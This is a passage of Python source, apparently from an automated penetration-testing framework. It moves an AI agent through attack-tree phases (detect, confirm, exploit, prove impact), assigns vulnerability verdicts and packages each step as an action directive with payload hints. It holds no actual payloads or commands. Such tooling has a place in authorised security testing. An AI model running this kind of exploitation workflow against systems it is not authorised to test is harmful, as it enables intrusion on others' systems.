            next_phase = phase_order[idx + 1] if idx + 1 < len(phase_order) else None
        except (ValueError, IndexError):
            next_phase = None

        if not next_phase:
            return None

        tree.current_phase = next_phase
        for node in tree.nodes.values():
            if node.phase == next_phase and node.status == NodeStatus.PENDING:
                return node
        return None

    def _previous_phase(self, phase: str) -> Optional[str]:
        """Get the phase before this one."""
        order = [NodePhase.DETECT, NodePhase.CONFIRM, NodePhase.EXPLOIT, NodePhase.PROVE_IMPACT]
        try:
            idx = order.index(phase)
            return order[idx - 1] if idx > 0 else None
        except ValueError:
            return None

    def _finalize_tree(self, tree: AttackTree) -> None:
        """Determine final verdict for a completed tree."""
        tree.completed_at = time.time()

        detect_success = any(
            n.status == NodeStatus.SUCCESS
            for n in tree.nodes.values()
            if n.phase == NodePhase.DETECT
        )
        confirm_success = any(
            n.status == NodeStatus.SUCCESS
            for n in tree.nodes.values()
            if n.phase == NodePhase.CONFIRM
        )
        exploit_success = any(
            n.status == NodeStatus.SUCCESS
            for n in tree.nodes.values()
            if n.phase == NodePhase.EXPLOIT
        )

        all_blocked = all(
            n.status == NodeStatus.BLOCKED
            for n in tree.nodes.values()
            if n.status != NodeStatus.PENDING
        )

        if all_blocked:
            tree.verdict = TreeVerdict.BLOCKED
        elif exploit_success:
            tree.verdict = TreeVerdict.VULNERABLE
        elif confirm_success:
            tree.verdict = TreeVerdict.VULNERABLE  # Confirmed = vulnerable even without full exploit
        elif detect_success:
            tree.verdict = TreeVerdict.INCONCLUSIVE  # Detected but not confirmed
        else:
            tree.verdict = TreeVerdict.NOT_VULNERABLE

        logger.info(
            "AttackTree finalized: %s on %s → %s (%d actions)",
            tree.vuln_type, tree.target_endpoint, tree.verdict, tree.total_actions,
        )

    def _complete_tree(self, tree_key: str) -> None:
        """Move a tree from active to completed."""
        if tree_key in self._active_trees:
            tree = self._active_trees.pop(tree_key)
            self._completed_trees[tree_key] = tree

    def _release_commitment(self) -> None:
        """Release commitment lock on current tree."""
        self._commitment_lock = None
        self._commitment_iterations = 0

    def _format_action(self, tree: AttackTree, node: AttackTreeNode) -> Dict[str, Any]:
        """Format a tree node as an action directive for the agent."""
        return {
            "source": "attack_tree",
            "tree_id": tree.tree_id,
            "tree_key": f"{tree.vuln_type}:{tree.target_endpoint}:{tree.target_param}",
            "node_id": node.node_id,
            "phase": node.phase,
            "title": node.title,
            "description": node.description,
            "action_type": node.action_type,
            "tool_hint": node.tool_hint,
            "target_endpoint": tree.target_endpoint,
            "target_param": tree.target_param,
            "vuln_type": tree.vuln_type,
            "payload_hints": node.payload_hints,
            "success_indicators": node.success_indicators,
            "failure_indicators": node.failure_indicators,
            "attempt": node.attempts + 1,
            "max_attempts": node.max_attempts,
        }
